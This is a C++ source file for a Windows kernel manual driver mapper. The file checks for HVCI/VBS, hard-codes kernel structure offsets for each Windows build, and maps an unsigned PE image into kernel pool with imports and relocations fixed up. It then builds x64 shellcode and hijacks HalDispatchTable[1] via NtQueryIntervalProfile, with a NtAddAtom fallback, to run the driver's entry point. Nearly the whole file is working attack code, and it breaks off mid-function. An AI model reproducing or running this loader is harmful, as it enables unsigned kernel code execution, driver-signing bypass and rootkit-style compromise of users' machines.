#include "driver_mapper.h"
#include "pattern_scan.h"
#include <fstream>

static bool IsHvciOrVbsActive() {
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (hNtdll) {
        typedef NTSTATUS(NTAPI* pNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
        auto nqsi = reinterpret_cast<pNtQuerySystemInformation>(
            GetProcAddress(hNtdll, "NtQuerySystemInformation"));
        if (nqsi) {
            struct SYS_CODE_INTEGRITY_INFO {
                ULONG Length;
                ULONG CodeIntegrityOptions;
            } sci{ sizeof(sci), 0 };
            if (nqsi(103 /*SystemCodeIntegrityInformation*/, &sci, sizeof(sci), nullptr) == 0) {
                if ((sci.CodeIntegrityOptions & 0x00003C00u) != 0) {
                    return true;
                }
            }
        }
    }

    auto readRegDword = [](const wchar_t* subkey, const wchar_t* val) -> DWORD {
        HKEY hk = nullptr;
        DWORD data = 0, sz = sizeof(data), type = 0;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey, 0, KEY_READ | KEY_WOW64_64KEY, &hk) == ERROR_SUCCESS) {
            if (RegQueryValueExW(hk, val, nullptr, &type, reinterpret_cast<LPBYTE>(&data), &sz) != ERROR_SUCCESS ||
                type != REG_DWORD) {
                data = 0;
            }
            RegCloseKey(hk);
        }
        return data;
    };

    if (readRegDword(L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity", L"Enabled") != 0)
        return true;
    if (readRegDword(L"SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\KeyGuard\\Status", L"IsSecureKernelRunning") != 0)
        return true;

    return false;
}

struct WindowsOffsets {
    uint64_t ThreadListHeadOffset;
    uint64_t ThreadListEntryOffset;
    uint64_t ActiveProcessLinksOffset;
    uint64_t DirectoryTableBaseOffset;
    uint64_t ImageFileNameOffset;
    uint64_t UniqueProcessIdOffset;
    uint64_t TimerTableOffset;
    uint64_t DpcRoutineOffset;
    uint64_t KTimerDpcOffset;
};

static WindowsOffsets g_Offsets = {0};
static bool g_OffsetsInitialized = false;

bool InitializeOffsets() {
    if (g_OffsetsInitialized) return true;

    typedef NTSTATUS(WINAPI* pRtlGetVersion)(PRTL_OSVERSIONINFOW);
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    pRtlGetVersion RtlGetVersion = (pRtlGetVersion)GetProcAddress(hNtdll, "RtlGetVersion");

    RTL_OSVERSIONINFOW osvi = {0};
    osvi.dwOSVersionInfoSize = sizeof(osvi);

    DWORD buildNumber = 0;
    if (RtlGetVersion && RtlGetVersion(&osvi) == 0) {
        buildNumber = osvi.dwBuildNumber;
    } else {

        HKEY hKey;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
                          0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            DWORD size = sizeof(DWORD);
            DWORD type = REG_DWORD;
            if (RegQueryValueExW(hKey, L"CurrentBuildNumber", NULL, &type,
                                 (LPBYTE)&buildNumber, &size) != ERROR_SUCCESS) {

                WCHAR buildStr[32] = {0};
                size = sizeof(buildStr);
                type = REG_SZ;
                if (RegQueryValueExW(hKey, L"CurrentBuildNumber", NULL, &type,
                                     (LPBYTE)buildStr, &size) == ERROR_SUCCESS) {
                    buildNumber = (DWORD)_wtoi(buildStr);
                }
            }
            RegCloseKey(hKey);
        }

        if (buildNumber == 0) {
            buildNumber = 19041;
            LOG_DEBUG("Could not detect build, assuming %lu", buildNumber);
        }
    }

    LOG_INFO("Windows Build: %lu", buildNumber);

    g_Offsets.DpcRoutineOffset = 0x18;
    g_Offsets.KTimerDpcOffset = 0x30;

    if (buildNumber >= 22000) {

        if (buildNumber >= 26000) {

            g_Offsets.ThreadListHeadOffset = 0x5E0;
            g_Offsets.ThreadListEntryOffset = 0x6B8;
            g_Offsets.ActiveProcessLinksOffset = 0x1D8;
            g_Offsets.DirectoryTableBaseOffset = 0x28;
            g_Offsets.ImageFileNameOffset = 0x338;
            g_Offsets.UniqueProcessIdOffset = 0x1D0;
            g_Offsets.TimerTableOffset = 0x3680;
        } else if (buildNumber >= 22621) {

            g_Offsets.ThreadListHeadOffset = 0x5E0;
            g_Offsets.ThreadListEntryOffset = 0x6B8;
            g_Offsets.ActiveProcessLinksOffset = 0x448;
            g_Offsets.DirectoryTableBaseOffset = 0x28;
            g_Offsets.ImageFileNameOffset = 0x5A8;
            g_Offsets.UniqueProcessIdOffset = 0x440;
            g_Offsets.TimerTableOffset = 0x3680;
        } else {

            g_Offsets.ThreadListHeadOffset = 0x5D8;
            g_Offsets.ThreadListEntryOffset = 0x6B0;
            g_Offsets.ActiveProcessLinksOffset = 0x448;
            g_Offsets.DirectoryTableBaseOffset = 0x28;
            g_Offsets.ImageFileNameOffset = 0x5A8;
            g_Offsets.UniqueProcessIdOffset = 0x440;
            g_Offsets.TimerTableOffset = 0x3680;
        }
    } else if (buildNumber >= 19041) {

        g_Offsets.ThreadListHeadOffset = 0x5E0;
        g_Offsets.ThreadListEntryOffset = 0x6B8;
        g_Offsets.ActiveProcessLinksOffset = 0x448;
        g_Offsets.DirectoryTableBaseOffset = 0x28;
        g_Offsets.ImageFileNameOffset = 0x5A8;
        g_Offsets.UniqueProcessIdOffset = 0x440;
        g_Offsets.TimerTableOffset = 0x3680;
    } else if (buildNumber >= 18362) {

        g_Offsets.ThreadListHeadOffset = 0x488;
        g_Offsets.ThreadListEntryOffset = 0x6A8;
        g_Offsets.ActiveProcessLinksOffset = 0x2F0;
        g_Offsets.DirectoryTableBaseOffset = 0x28;
        g_Offsets.ImageFileNameOffset = 0x450;
        g_Offsets.UniqueProcessIdOffset = 0x2E8;
        g_Offsets.TimerTableOffset = 0x3600;
    } else if (buildNumber >= 17763) {

        g_Offsets.ThreadListHeadOffset = 0x488;
        g_Offsets.ThreadListEntryOffset = 0x6A8;
        g_Offsets.ActiveProcessLinksOffset = 0x2E8;
        g_Offsets.DirectoryTableBaseOffset = 0x28;
        g_Offsets.ImageFileNameOffset = 0x450;
        g_Offsets.UniqueProcessIdOffset = 0x2E0;
        g_Offsets.TimerTableOffset = 0x3600;
    } else if (buildNumber >= 17134) {

        g_Offsets.ThreadListHeadOffset = 0x480;
        g_Offsets.ThreadListEntryOffset = 0x698;
        g_Offsets.ActiveProcessLinksOffset = 0x2E8;
        g_Offsets.DirectoryTableBaseOffset = 0x28;
        g_Offsets.ImageFileNameOffset = 0x450;
        g_Offsets.UniqueProcessIdOffset = 0x2E0;
        g_Offsets.TimerTableOffset = 0x3600;
    } else {

        g_Offsets.ThreadListHeadOffset = 0x478;
        g_Offsets.ThreadListEntryOffset = 0x690;
        g_Offsets.ActiveProcessLinksOffset = 0x2E8;
        g_Offsets.DirectoryTableBaseOffset = 0x28;
        g_Offsets.ImageFileNameOffset = 0x450;
        g_Offsets.UniqueProcessIdOffset = 0x2E0;
        g_Offsets.TimerTableOffset = 0x3580;
    }

    LOG_DEBUG("Offsets: ThreadListHead=0x%llX ThreadListEntry=0x%llX TimerTable=0x%llX",
        g_Offsets.ThreadListHeadOffset, g_Offsets.ThreadListEntryOffset, g_Offsets.TimerTableOffset);

    g_OffsetsInitialized = true;
    return true;
}

bool DriverMapper::ParsePE(const std::vector<uint8_t>& data, PEInfo& info) {
    if (data.size() < sizeof(IMAGE_DOS_HEADER)) {
        LOG_ERROR("Invalid PE: too small");
        return false;
    }

    memcpy(&info.dosHeader, data.data(), sizeof(IMAGE_DOS_HEADER));

    if (info.dosHeader.e_magic != IMAGE_DOS_SIGNATURE) {
        LOG_ERROR("Invalid PE: bad DOS signature");
        return false;
    }

    if (data.size() < info.dosHeader.e_lfanew + sizeof(IMAGE_NT_HEADERS64)) {
        LOG_ERROR("Invalid PE: NT headers out of bounds");
        return false;
    }

    memcpy(&info.ntHeaders, data.data() + info.dosHeader.e_lfanew, sizeof(IMAGE_NT_HEADERS64));

    if (info.ntHeaders.Signature != IMAGE_NT_SIGNATURE) {
        LOG_ERROR("Invalid PE: bad NT signature");
        return false;
    }

    if (info.ntHeaders.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        LOG_ERROR("Invalid PE: not x64");
        return false;
    }

    uint64_t sectionOffset = info.dosHeader.e_lfanew + sizeof(IMAGE_NT_HEADERS64);
    info.sections.resize(info.ntHeaders.FileHeader.NumberOfSections);

    for (WORD i = 0; i < info.ntHeaders.FileHeader.NumberOfSections; i++) {
        if (data.size() < sectionOffset + sizeof(IMAGE_SECTION_HEADER)) {
            LOG_ERROR("Invalid PE: section out of bounds");
            return false;
        }
        memcpy(&info.sections[i], data.data() + sectionOffset, sizeof(IMAGE_SECTION_HEADER));
        sectionOffset += sizeof(IMAGE_SECTION_HEADER);
    }

    info.imageSize = info.ntHeaders.OptionalHeader.SizeOfImage;
    info.entryPoint = info.ntHeaders.OptionalHeader.AddressOfEntryPoint;

    LOG_INFO("PE parsed: ImageSize=0x%llX EntryPoint=0x%llX Sections=%u",
        info.imageSize, info.entryPoint, info.ntHeaders.FileHeader.NumberOfSections);

    return true;
}

uint64_t DriverMapper::AllocateKernelMemory(size_t size) {
    LOG_DEBUG("Allocating kernel memory: 0x%zX bytes", size);

    uint64_t poolAddress = KernelMemory::AllocateGuardedRegion(size);

    if (poolAddress == 0) {
        LOG_ERROR("Failed to allocate kernel region");
        return 0;
    }

    LOG_INFO("Allocated kernel region at: 0x%llX (0x%zX bytes, RW)", poolAddress, size);
    return poolAddress;
}

bool DriverMapper::MapSections(uint64_t kernelBase, const std::vector<uint8_t>& imageData, const PEInfo& info) {
    LOG_DEBUG("Mapping PE sections to kernel pool...");

    // Zero the whole image first. Sections like .data often have SizeOfRawData=0
    // (BSS only). Skipping them leaves garbage globals — e.g. g_initialized==true
    // with an uninitialized KEVENT → KeSetEvent NULL-deref BSOD on shutdown().
    {
        size_t imageSize = info.imageSize ? info.imageSize
                                          : info.ntHeaders.OptionalHeader.SizeOfImage;
        if (imageSize == 0) imageSize = 0x1000;
        std::vector<uint8_t> zeros(imageSize, 0);
        if (!KernelMemory::WriteToPool(kernelBase, zeros.data(), zeros.size())) {
            LOG_ERROR("Failed to zero image at 0x%llX", kernelBase);
            return false;
        }
    }

    size_t headerSize = info.ntHeaders.OptionalHeader.SizeOfHeaders;
    if (!KernelMemory::WriteToPool(kernelBase, imageData.data(), headerSize)) {
        LOG_ERROR("Failed to map headers");
        return false;
    }

    for (const auto& section : info.sections) {
        uint64_t destAddr = kernelBase + section.VirtualAddress;
        size_t vsize = section.Misc.VirtualSize;
        size_t rsize = section.SizeOfRawData;
        if (vsize == 0 && rsize == 0) continue;

        size_t copySize = min(rsize, vsize ? vsize : rsize);
        if (copySize > 0 && section.PointerToRawData != 0) {
            if (section.PointerToRawData + copySize > imageData.size()) {
                LOG_ERROR("Invalid PE: section %.8s raw out of bounds", section.Name);
                return false;
            }
            const uint8_t* srcData = imageData.data() + section.PointerToRawData;
            if (!KernelMemory::WriteToPool(destAddr, srcData, copySize)) {
                LOG_ERROR("Failed to map section %.8s", section.Name);
                return false;
            }
        }

        // Explicitly zero BSS tail (VirtualSize > RawSize) even after image wipe.
        if (vsize > copySize) {
            std::vector<uint8_t> z(vsize - copySize, 0);
            if (!KernelMemory::WriteToPool(destAddr + copySize, z.data(), z.size())) {
                LOG_ERROR("Failed to zero BSS for %.8s", section.Name);
                return false;
            }
        }

        LOG_DEBUG("Mapped section %.8s at 0x%llX (raw=0x%llX virt=0x%llX)",
            section.Name, destAddr, (unsigned long long)copySize,
            (unsigned long long)(vsize ? vsize : copySize));
    }

    LOG_INFO("All sections mapped successfully");
    return true;
}

bool DriverMapper::ProcessRelocations(uint64_t kernelBase, const std::vector<uint8_t>& imageData, const PEInfo& info) {
    LOG_DEBUG("Processing relocations...");

    uint64_t delta = kernelBase - info.ntHeaders.OptionalHeader.ImageBase;
    if (delta == 0) {
        LOG_INFO("No relocations needed (loaded at preferred base)");
        return true;
    }

    IMAGE_DATA_DIRECTORY relocDir = info.ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (relocDir.VirtualAddress == 0 || relocDir.Size == 0) {
        LOG_INFO("No relocation directory");
        return true;
    }

    std::vector<uint8_t> relocData(relocDir.Size);
    if (!KernelMemory::ReadFromPool(kernelBase + relocDir.VirtualAddress, relocData.data(), relocDir.Size)) {
        LOG_ERROR("Failed to read relocation directory");
        return false;
    }

    size_t offset = 0;
    int relocCount = 0;

    while (offset < relocDir.Size) {
        IMAGE_BASE_RELOCATION* reloc = (IMAGE_BASE_RELOCATION*)(relocData.data() + offset);
        if (reloc->SizeOfBlock == 0) break;

        uint64_t pageRVA = reloc->VirtualAddress;
        uint32_t entryCount = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(IMAGE_RELOC);
        IMAGE_RELOC* entries = (IMAGE_RELOC*)((uint8_t*)reloc + sizeof(IMAGE_BASE_RELOCATION));

        for (uint32_t i = 0; i < entryCount; i++) {
            if (entries[i].Type == IMAGE_REL_BASED_DIR64) {
                uint64_t fixupAddr = kernelBase + pageRVA + entries[i].Offset;
                uint64_t value = 0;

                if (!KernelMemory::ReadFromPool(fixupAddr, &value, 8)) {
                    LOG_ERROR("Failed to read relocation target");
                    return false;
                }

                value += delta;

                if (!KernelMemory::WriteToPool(fixupAddr, &value, 8)) {
                    LOG_ERROR("Failed to write relocation");
                    return false;
                }

                relocCount++;
            }
        }

        offset += reloc->SizeOfBlock;
    }

    LOG_INFO("Processed %d relocations (delta=0x%llX)", relocCount, delta);
    return true;
}

bool DriverMapper::ResolveImports(uint64_t kernelBase, const std::vector<uint8_t>& imageData, const PEInfo& info) {
    LOG_DEBUG("Resolving imports...");

    IMAGE_DATA_DIRECTORY importDir = info.ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (importDir.VirtualAddress == 0 || importDir.Size == 0) {
        LOG_INFO("No imports to resolve");
        return true;
    }

    std::vector<uint8_t> importData(importDir.Size);
    if (!KernelMemory::ReadFromPool(kernelBase + importDir.VirtualAddress, importData.data(), importDir.Size)) {
        LOG_ERROR("Failed to read import directory");
        return false;
    }

    IMAGE_IMPORT_DESCRIPTOR* importDesc = (IMAGE_IMPORT_DESCRIPTOR*)importData.data();
    int importCount = 0;

    for (int i = 0; importDesc[i].Name != 0; i++) {

        char dllName[256] = { 0 };
        if (!KernelMemory::ReadFromPool(kernelBase + importDesc[i].Name, dllName, sizeof(dllName) - 1)) {
            LOG_ERROR("Failed to read DLL name");
            return false;
        }

        LOG_DEBUG("Resolving imports from %s", dllName);

        uint64_t moduleBase = GetKernelModuleBase(dllName);
        if (moduleBase == 0) {
            LOG_ERROR("Failed to find kernel module: %s", dllName);
            return false;
        }

        uint64_t thunkRVA = importDesc[i].FirstThunk;
        uint64_t originalThunkRVA = importDesc[i].OriginalFirstThunk;
        if (originalThunkRVA == 0) originalThunkRVA = thunkRVA;

        for (int j = 0; ; j++) {
            uint64_t thunkValue = 0;

            if (!KernelMemory::ReadFromPool(kernelBase + originalThunkRVA + j * 8, &thunkValue, 8)) {
                break;
            }

            if (thunkValue == 0) break;

            uint64_t functionAddr = 0;

            if (thunkValue & 0x8000000000000000) {
                uint16_t ordinal = thunkValue & 0xFFFF;
                LOG_ERROR("  Unsupported import by ordinal: %u", ordinal);
                return false;
            }
            else {

                char functionName[256] = { 0 };
                if (!KernelMemory::ReadFromPool(kernelBase + thunkValue + 2, functionName, sizeof(functionName) - 1)) {
                    LOG_ERROR("Failed to read function name");
                    return false;
                }

                functionAddr = GetKernelExport(moduleBase, functionName);
                if (functionAddr == 0) {
                    LOG_ERROR("  Failed to resolve: %s", functionName);
                    return false;
                }

                LOG_DEBUG("  %s -> 0x%llX", functionName, functionAddr);
            }

            if (!KernelMemory::WriteToPool(kernelBase + thunkRVA + j * 8, &functionAddr, 8)) {
                LOG_ERROR("Failed to write IAT entry");
                return false;
            }

            importCount++;
        }
    }

    LOG_INFO("Resolved %d imports", importCount);
    return true;
}

uint64_t DriverMapper::GetKernelModuleBase(const std::string& moduleName) {

    if (_stricmp(moduleName.c_str(), "ntoskrnl.exe") == 0) {
        return KernelMemory::GetNtoskrnlBase();
    }

    LOG_DEBUG("Using ntoskrnl base for module: %s", moduleName.c_str());
    return KernelMemory::GetNtoskrnlBase();
}

uint64_t DriverMapper::GetKernelExport(uint64_t moduleBase, const std::string& exportName) {
    if (moduleBase == 0 || exportName.empty()) return 0;
    if (moduleBase == KernelMemory::GetNtoskrnlBase()) {
        if (uint64_t addr = KernelMemory::GetKernelExport(exportName.c_str())) {
            return addr;
        }
    }

    IMAGE_DOS_HEADER dosHeader;
    if (!KernelMemory::Read(moduleBase, dosHeader)) {
        return 0;
    }

    IMAGE_NT_HEADERS64 ntHeaders;
    if (!KernelMemory::Read(moduleBase + dosHeader.e_lfanew, ntHeaders)) {
        return 0;
    }

    IMAGE_DATA_DIRECTORY exportDir = ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (exportDir.VirtualAddress == 0) {
        return 0;
    }

    IMAGE_EXPORT_DIRECTORY exportDirectory;
    if (!KernelMemory::Read(moduleBase + exportDir.VirtualAddress, exportDirectory)) {
        return 0;
    }

    std::vector<uint32_t> functions(exportDirectory.NumberOfFunctions);
    std::vector<uint32_t> names(exportDirectory.NumberOfNames);
    std::vector<uint16_t> ordinals(exportDirectory.NumberOfNames);

    if (!KernelMemory::Read(moduleBase + exportDirectory.AddressOfFunctions,
        functions.data(), functions.size() * sizeof(uint32_t))) {
        return 0;
    }

    if (!KernelMemory::Read(moduleBase + exportDirectory.AddressOfNames,
        names.data(), names.size() * sizeof(uint32_t))) {
        return 0;
    }

    if (!KernelMemory::Read(moduleBase + exportDirectory.AddressOfNameOrdinals,
        ordinals.data(), ordinals.size() * sizeof(uint16_t))) {
        return 0;
    }

    for (uint32_t i = 0; i < exportDirectory.NumberOfNames; i++) {
        char name[256] = { 0 };
        if (!KernelMemory::Read(moduleBase + names[i], name, sizeof(name) - 1)) {
            continue;
        }

        if (_stricmp(name, exportName.c_str()) == 0) {
            uint16_t ordinal = ordinals[i];
            uint32_t functionRVA = functions[ordinal];
            return moduleBase + functionRVA;
        }
    }

    return 0;
}

bool DriverMapper::CallEntryPoint(uint64_t kernelBase, uint64_t entryPoint, size_t imageSize) {
    uint64_t entryPointAddr = kernelBase + entryPoint;
    LOG_INFO("Calling driver entry point at: 0x%llX", entryPointAddr);

    // Ensure entry page is RX (never RWX 0x40).
    const uint64_t entryPage = entryPointAddr & ~0xFFFULL;
    (void)imageSize;
    if (!KernelMemory::SetGuardedProtection(entryPage, 0x1000, 0x20 /*PAGE_EXECUTE_READ*/) &&
        !KernelMemory::MakeExecutable(entryPage, 0x1000))
    {
        LOG_ERROR("CallEntryPoint: entry at 0x%llX is not executable", entryPointAddr);
        return false;
    }

    // Fake DRIVER_OBJECT — NULL rcx BSODs many entries.
    constexpr size_t kFakeDriverObjectSize = 0x200;
    uint64_t fakeDriverObject = KernelMemory::AllocateGuardedRegion(0x1000);
    if (!fakeDriverObject) {
        LOG_ERROR("Failed to allocate fake DRIVER_OBJECT");
        return false;
    }
    std::vector<uint8_t> zeros(kFakeDriverObjectSize, 0);
    if (!KernelMemory::WriteToPool(fakeDriverObject, zeros.data(), zeros.size())) {
        KernelMemory::FreeGuardedRegion(fakeDriverObject, 0x1000);
        return false;
    }
    uint64_t driverStart = kernelBase;
    uint32_t driverSize = (uint32_t)imageSize;
    uint64_t mmFreeFn = PatternScan::FindMmAllocateIndependentPages()
                            ? PatternScan::FindMmFreeIndependentPages()
                            : 0;
    KernelMemory::WriteToPool(fakeDriverObject + 0x18, &driverStart, sizeof(driverStart));
    KernelMemory::WriteToPool(fakeDriverObject + 0x20, &driverSize, sizeof(driverSize));
    KernelMemory::WriteToPool(fakeDriverObject + 0x28, &mmFreeFn, sizeof(mmFreeFn));

    uint64_t ntoskrnl = KernelMemory::GetNtoskrnlBase();
    uint64_t beaconPage = KernelMemory::AllocateGuardedRegion(0x1000);
    uint64_t shellPage  = KernelMemory::AllocateGuardedRegion(0x1000);
    if (!ntoskrnl || !beaconPage || !shellPage) {
        if (beaconPage) KernelMemory::FreeGuardedRegion(beaconPage, 0x1000);
        if (shellPage)  KernelMemory::FreeGuardedRegion(shellPage, 0x1000);
        KernelMemory::FreeGuardedRegion(fakeDriverObject, 0x1000);
        LOG_ERROR("Failed to allocate entry-call pages");
        return false;
    }
    KernelMemory::WriteToPool(beaconPage, zeros.data(), 0x100);

    auto shellcode = BuildShellcode(entryPointAddr, /*original*/0, beaconPage,
                                    fakeDriverObject, /*RegistryPath*/0);

    // Prefer HalDispatch — if NtAddAtom jmp lands on NX pool mid-call, the
    // hook is left patched (chkimg) and the machine bugchecks.
    bool ok = ExecuteViaHalDispatch(shellPage, shellcode, ntoskrnl, beaconPage);
    if (!ok) {
        LOG_INFO("HalDispatch entry failed — falling back to NtAddAtom gate");
        bool entryExec =
            KernelMemory::SetGuardedProtection(entryPage, 0x1000, 0x20 /*PAGE_EXECUTE_READ*/) ||
            KernelMemory::MakeExecutable(entryPage, 0x1000);
        if (!entryExec) {
            LOG_ERROR("Refusing NtAddAtom fallback: entry page not executable");
            ok = false;
        } else {
            NTSTATUS status = 0;
            ok = KernelMemory::CallKernelFunction(&status, entryPointAddr,
                                                  fakeDriverObject, (uint64_t)0);
            if (ok && !NT_SUCCESS(status)) {
                LOG_ERROR("DriverEntry returned 0x%lX", status);
                ok = false;
            }
        }
    }

    KernelMemory::FreeGuardedRegion(shellPage, 0x1000);
    KernelMemory::FreeGuardedRegion(beaconPage, 0x1000);
    KernelMemory::FreeGuardedRegion(fakeDriverObject, 0x1000);

    if (!ok) {
        LOG_ERROR("Failed to call driver entry point");
        return false;
    }

    LOG_INFO("*** DRIVER EXECUTED SUCCESSFULLY ***");
    return true;
}

std::vector<uint8_t> DriverMapper::BuildShellcode(uint64_t targetAddr, uint64_t originalAddr, uint64_t beaconAddr,
                                                   uint64_t arg1, uint64_t arg2) {

    std::vector<uint8_t> code;

    auto add = [&code](std::initializer_list<uint8_t> bytes) {
        code.insert(code.end(), bytes);
    };

    auto addImm64 = [&code](uint64_t val) {
        for (int i = 0; i < 8; i++) {
            code.push_back((uint8_t)(val >> (i * 8)));
        }
    };

    size_t beaconOffset = 0;
    size_t targetOffset = 0;
    size_t originalOffset = 0;

    add({0x9C});
    add({0x50});
    add({0x51});
    add({0x52});
    add({0x53});
    add({0x55});
    add({0x56});
    add({0x57});
    add({0x41, 0x50});
    add({0x41, 0x51});
    add({0x41, 0x52});
    add({0x41, 0x53});
    add({0x41, 0x54});
    add({0x41, 0x55});
    add({0x41, 0x56});
    add({0x41, 0x57});

    if (beaconAddr != 0) {
        add({0x48, 0xB8});
        beaconOffset = code.size();
        addImm64(beaconAddr);

        add({0x48, 0xBB});
        addImm64(0xDEADC0DE600DB33F);
        add({0x48, 0x89, 0x18});
    } else {

        for (int i = 0; i < 23; i++) code.push_back(0x90);
        beaconOffset = 0;
    }

    add({0x48, 0x89, 0xE5});
    add({0x48, 0x83, 0xE4, 0xF0});
    add({0x48, 0x83, 0xEC, 0x20});

    // DriverEntry(DriverObject, RegistryPath) — pass real args (was xor→NULL).
    add({0x48, 0xB9});
    addImm64(arg1);
    add({0x48, 0xBA});
    addImm64(arg2);
    add({0x48, 0xB8});
    targetOffset = code.size();
    addImm64(targetAddr);
    add({0xFF, 0xD0});

    add({0x48, 0x89, 0xEC});

    add({0x48, 0xC7, 0xC0, 0x01, 0x00, 0x00, 0xC0});

    add({0x48, 0x89, 0x44, 0x24, 0x70});

    add({0x41, 0x5F});
    add({0x41, 0x5E});
    add({0x41, 0x5D});
    add({0x41, 0x5C});
    add({0x41, 0x5B});
    add({0x41, 0x5A});
    add({0x41, 0x59});
    add({0x41, 0x58});
    add({0x5F});
    add({0x5E});
    add({0x5D});
    add({0x5B});
    add({0x5A});
    add({0x59});
    add({0x58});
    add({0x9D});

    add({0x48, 0xB8});
    originalOffset = code.size();
    addImm64(originalAddr);
    add({0x48, 0x85, 0xC0});
    add({0x74, 0x02});
    add({0xFF, 0xE0});
    add({0xC3});

    LOG_DEBUG("Shellcode built: size=%zu, beacon@%zu, target@%zu, original@%zu",
              code.size(), beaconOffset, targetOffset, originalOffset);

    return code;
}

static void GetShellcodeAddresses(const std::vector<uint8_t>& shellcode,
                                   uint64_t& beaconAddr, uint64_t& targetAddr) {
    // Layout (with beacon block):
    //   pushes (24) + mov rax,beacon (10; imm @ 26) + mov rbx/imm + mov [rax],rbx (13)
    //   + frame setup (11) + mov rcx,imm (10) + mov rdx,imm (10) + mov rax,target (10; imm @ 2)
    // Beacon imm @ 26, target imm @ 24+23+11+10+10+2 = 80
    const size_t BEACON_OFFSET = 26;
    const size_t TARGET_OFFSET = 80;

    if (shellcode.size() > TARGET_OFFSET + 8) {
        beaconAddr = *(uint64_t*)&shellcode[BEACON_OFFSET];
        targetAddr = *(uint64_t*)&shellcode[TARGET_OFFSET];
    } else {
        beaconAddr = 0;
        targetAddr = 0;
    }
}

bool DriverMapper::ExecuteViaHalDispatch(uint64_t shellcodeAddr, const std::vector<uint8_t>& shellcode,
                                          uint64_t ntoskrnl, uint64_t beaconAddr) {

    uint64_t HalDispatchTable = GetKernelExport(ntoskrnl, "HalDispatchTable");
    if (HalDispatchTable == 0) {
        LOG_DEBUG("HalDispatchTable not found");
        return false;
    }

    LOG_DEBUG("HalDispatchTable at: 0x%llX", HalDispatchTable);

    uint64_t targetSlot = HalDispatchTable + 8;

    uint64_t originalValue = 0;
    // Prefer pool-style R/W (MmGetPhysicalAddress) — HalDispatchTable may not
    // be in the Superfetch snapshot taken at init.
    if (!KernelMemory::ReadFromPool(targetSlot, &originalValue, sizeof(originalValue)) &&
        !KernelMemory::Read(targetSlot, originalValue)) {
        LOG_ERROR("Failed to read HalDispatchTable[1]");
        return false;
    }

    LOG_DEBUG("Original HalDispatchTable[1] = 0x%llX", originalValue);

    // Wrap with atomic one-shot gate so concurrent cores hitting HalDispatchTable[1]
    // immediately tail-call originalValue without double-executing DriverEntry.
    std::vector<uint8_t> gatedShellcode;
    {
        auto pushU64 = [&gatedShellcode](uint64_t v) {
            for (int i = 0; i < 8; ++i) gatedShellcode.push_back((uint8_t)(v >> (i * 8)));
        };
        // mov rax, beaconAddr + 8
        gatedShellcode.push_back(0x48); gatedShellcode.push_back(0xB8);
        pushU64(beaconAddr + 8);
        // lock bts dword ptr [rax], 0
        gatedShellcode.push_back(0xF0); gatedShellcode.push_back(0x0F);
        gatedShellcode.push_back(0xBA); gatedShellcode.push_back(0x28);
        gatedShellcode.push_back(0x00);
        // jc rel32 -> concurrent callers tail-call originalValue
        gatedShellcode.push_back(0x0F); gatedShellcode.push_back(0x82);
        const size_t relPos = gatedShellcode.size();
        for (int i = 0; i < 4; ++i) gatedShellcode.push_back(0x00);

        gatedShellcode.insert(gatedShellcode.end(), shellcode.begin(), shellcode.end());

        const size_t skipTarget = gatedShellcode.size();
        const int32_t rel = (int32_t)(skipTarget - (relPos + 4));
        memcpy(&gatedShellcode[relPos], &rel, sizeof(rel));

        // mov rax, originalValue ; test rax, rax ; jz +2 ; jmp rax ; xor eax, eax ; ret
        gatedShellcode.push_back(0x48); gatedShellcode.push_back(0xB8);
        pushU64(originalValue);
        gatedShellcode.push_back(0x48); gatedShellcode.push_back(0x85); gatedShellcode.push_back(0xC0);
        gatedShellcode.push_back(0x74); gatedShellcode.push_back(0x02);
        gatedShellcode.push_back(0xFF); gatedShellcode.push_back(0xE0);
        gatedShellcode.push_back(0x33); gatedShellcode.push_back(0xC0);
        gatedShellcode.push_back(0xC3);
    }

    if (gatedShellcode.size() > 0x1000) {
        LOG_ERROR("Gated shellcode exceeds page size");
        return false;
    }

    // Write shellcode while RW, then flip to RX (0x20) before hijack.
    if (!KernelMemory::WriteToPool(shellcodeAddr, gatedShellcode.data(), gatedShellcode.size())) {
        LOG_ERROR("Failed to write shellcode for HalDispatch");
        return false;
    }

    if (!KernelMemory::SetGuardedProtection(shellcodeAddr, 0x1000, 0x20 /*PAGE_EXECUTE_READ*/) &&
        !KernelMemory::MakeExecutable(shellcodeAddr, 0x1000)) {
        LOG_ERROR("Shellcode page 0x%llX not executable", shellcodeAddr);
        return false;
    }

    LOG_DEBUG("Shellcode written at: 0x%llX (%zu bytes)", shellcodeAddr, gatedShellcode.size());

    typedef NTSTATUS(NTAPI* pNtQueryIntervalProfile)(ULONG ProfileSource, PULONG Interval);
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    pNtQueryIntervalProfile NtQueryIntervalProfile =
        (pNtQueryIntervalProfile)GetProcAddress(hNtdll, "NtQueryIntervalProfile");

    if (NtQueryIntervalProfile == nullptr) {
        LOG_ERROR("NtQueryIntervalProfile not found in ntdll");
        return false;
    }

    LOG_INFO("*** HIJACKING HalDispatchTable[1] ***");

    if (!KernelMemory::WriteToPool(targetSlot, &shellcodeAddr, sizeof(shellcodeAddr)) &&
        !KernelMemory::Write(targetSlot, shellcodeAddr)) {
        LOG_ERROR("Failed to hijack HalDispatchTable[1]");
        return false;
    }

    LOG_DEBUG("HalDispatchTable[1] hijacked to 0x%llX", shellcodeAddr);

    ULONG interval = 0;
    NTSTATUS status = NtQueryIntervalProfile(2, &interval); // ProfileInterval / HalDispatch[1]
    LOG_DEBUG("NtQueryIntervalProfile returned: 0x%lX", status);

    if (!KernelMemory::WriteToPool(targetSlot, &originalValue, sizeof(originalValue)) &&
        !KernelMemory::Write(targetSlot, originalValue)) {
